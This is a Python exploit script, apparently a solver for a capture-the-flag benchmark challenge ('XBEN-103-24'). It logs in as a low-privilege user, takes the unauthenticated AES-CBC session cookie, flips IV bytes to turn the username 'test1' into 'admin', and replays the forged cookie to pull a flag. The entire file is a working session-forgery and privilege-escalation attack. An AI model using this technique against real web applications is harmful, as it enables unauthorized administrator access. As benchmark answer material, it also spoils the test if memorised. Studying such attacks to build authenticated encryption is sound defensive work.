# XBEN-103-24: AES-CBC session cookie without MAC; flip IV bytes to turn "test1" into "admin".
import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k): return None
op = urllib.request.build_opener(NoRedirect)
user = 'test1'
try:
    op.open(base + '/login', urllib.parse.urlencode({'username': user, 'password': 'test1'}).encode(), timeout=10)
    sys.exit(1)
except urllib.error.HTTPError as e:
    cookie = bytearray(bytes.fromhex(re.search(r'session=([0-9a-f]+)', e.headers.get('Set-Cookie', '')).group(1)))
for i, (a, b) in enumerate(zip(user.encode(), b'admin')):
    cookie[i] ^= a ^ b
req = urllib.request.Request(base + '/welcome', headers={'Cookie': 'session=' + cookie.hex()})
body = urllib.request.urlopen(req, timeout=10).read().decode(errors='replace')
m = re.search(r'FLAG\{[^}]+\}', body)
if m:
    print(m.group(0)); sys.exit(0)
print(body); sys.exit(1)
